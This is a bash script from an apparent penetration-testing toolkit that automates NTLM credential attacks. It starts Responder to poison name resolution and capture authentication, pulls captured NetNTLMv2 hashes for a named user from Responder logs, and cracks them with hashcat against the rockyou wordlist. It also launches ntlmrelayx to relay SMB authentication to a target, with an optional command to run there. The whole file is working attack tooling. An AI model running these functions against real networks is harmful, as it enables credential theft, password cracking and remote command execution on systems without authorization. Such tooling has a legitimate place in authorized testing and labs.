#!/bin/bash
SCRIPTDIR=$(dirname "${BASH_SOURCE[0]}")
start_responder() {
    local responder_log="log/responder.log"
    if [ ! -z "$log_dir" ]; then
        responder_log="$log_dir/responder.log"
    fi
    if [[ -z "$responder_ip" ]]; then
        responder_ip=$(get_host_ip)
    fi
    if pgrep -f "Responder.py -I tun0"; then
        echo "Responder is already running."
        return 1
    fi
    if grep -q "line_buffering=True" /usr/share/responder/Responder.py; then
        echo "Responder is already configured for line buffering."
    else
        echo "Configuring Responder for line buffering..."
        sudo sed -E -i '/import ssl/a import sys\nsys.stdout.reconfigure(line_buffering=True)' /usr/share/responder/Responder.py
    fi
    sudo /usr/share/responder/Responder.py -I tun0 | tee >(remove_color_to_log >> $responder_log) 
}

stop_responder() {
    if pgrep -f "Responder.py -I tun0"; then
        echo "Stopping Responder..."
        sudo pkill -f "Responder.py -I tun0"
    else
        echo "No Responder is running."
    fi
}

get_ntlm_hash_from_responder() {
    get_responder_ntlm "$1"
}

get_responder_ntlm() {
    local user=$1
    if [[ -z $user ]]; then
        echo "Username must be provided to get NTLM hash from Responder."
        return 1
    fi
    if [[ -z "$response_type" ]]; then
        response_type="SMB-NTLMv2-SSP"
    fi
    if [[ -z "$target_ip" ]]; then
        target_ip=$ip
        echo "Target IP not specified, using $target_ip"
    fi
    local ip="$target_ip"
    if [[ ! -z "$responder_target_ip" ]]; then
        ip="$responder_target_ip"
    fi
    echo "Looking for responder logs for IP $ip and user $user"
    local responder_txt="/usr/share/responder/logs/$response_type-$ip.txt"
    if [ -f "$responder_txt" ]; then
        ntlm_hash=$(cat "$responder_txt" | grep $user | tail -n 1)
        echo "NTLM hash found: $ntlm_hash for $user"
        echo "$ntlm_hash" > hashes.$user
        hash_file="hashes.$user"
    else
        echo "Could not find the responder file $responder_txt"
    fi   
}

get_ntlm_password(){
    local user=$1
    local password=""
    if [ -f "$user.hash" ]; then
        hashid $user.hash >> $trail_log
        hashcat --help | grep -i "ntlm" >> $trail_log
        hashcat -m 5600 $user.hash /usr/share/wordlists/rockyou.txt >> $trail_log
        local user_upper=${user^^}  
        password=$(hashcat --show $user.hash | grep $user_upper | awk -F ":" '{print $7}'  )
    fi
    echo "$password"
}

get_hash_from_responder_txt() {
    if [[ -z "$target_ip" ]]; then
        echo "Target IP must be set before running Responder."
        return 1
    fi
    if [[ -z "$target_username" ]]; then
        echo "Target username must be set before running Responder."
        return 1
    fi
    if [[ -z "$responder_txt" ]]; then
        if [[ -z "$target_ip" ]]; then
            echo "Target IP must be set before running Responder."
            return 1
        fi
        if [[ -z "$target_protocol" ]]; then
            target_protocol="SMB"
        fi
        if [[ -z "$target_hash_mode" ]]; then
            target_hash_mode="NTLMv2-SSP"
        fi        
        responder_txt="${target_protocol}-${target_hash_mode}-${target_ip}.txt"
        responder_txt="/usr/share/responder/logs/$responder_txt"
    fi
    if [[ ! -f "$responder_txt" ]] || [[ ! -s "$responder_txt" ]]; then
        echo "Responder text file $responder_txt not found or empty."
        return 1
    fi
    ntlm_hash=$(cat "$responder_txt" | grep -i "$target_username" | tail -n 1)    
    if [[ -z "$ntlm_hash" ]]; then
        echo "NTLM hash for user $target_username not found in Responder text file."
        return 1
    fi
    if [[ -z "$hash_file" ]]; then
        hash_file="hashes.$target_username"        
    fi
    echo "Going to save NTLM hash to $hash_file"
    echo "$ntlm_hash" > "$hash_file"
}

start_ntlmrelay() {
    if [[ -z "$target_ip" ]]; then
        echo "Target IP must be set before running ntlmrelay."
        return 1
    fi
    echo "Starting ntlmrelay on target IP: $target_ip"
    
    local ntlmrelay_additional_options_internal=$ntlmrelay_additional_options
    if [[ ! -z "$cmd" ]]; then
        ntlmrelay_additional_options_internal+=" -c \"$cmd\""
    fi
    if pgrep -f "ntlmrelayx"; then
        echo "ntlmrelay is already running, skipping."
        return 0
    fi
    local relay_command="ntlmrelayx.py --no-http-server -smb2support -t $target_ip $ntlmrelay_additional_options_internal"
    echo $relay_command
    eval "$relay_command" | tee -a $trail_log

}

stop_ntlmrelay() {
    if pgrep -f "ntlmrelayx"; then
        echo "Stopping ntlmrelay..."
        sudo pkill -f "ntlmrelayx"
    else
        echo "No ntlmrelay process found."
    fi
}


if [[ "${BASH_SOURCE[0]}" == "$0" ]]; then    
    project=$(pwd)
    source $SCRIPTDIR/general.sh
    source $SCRIPTDIR/network.sh
    if [[ "$1" == "stop" ]]; then
        stop_responder
        exit 0
    fi
    start_responder
fi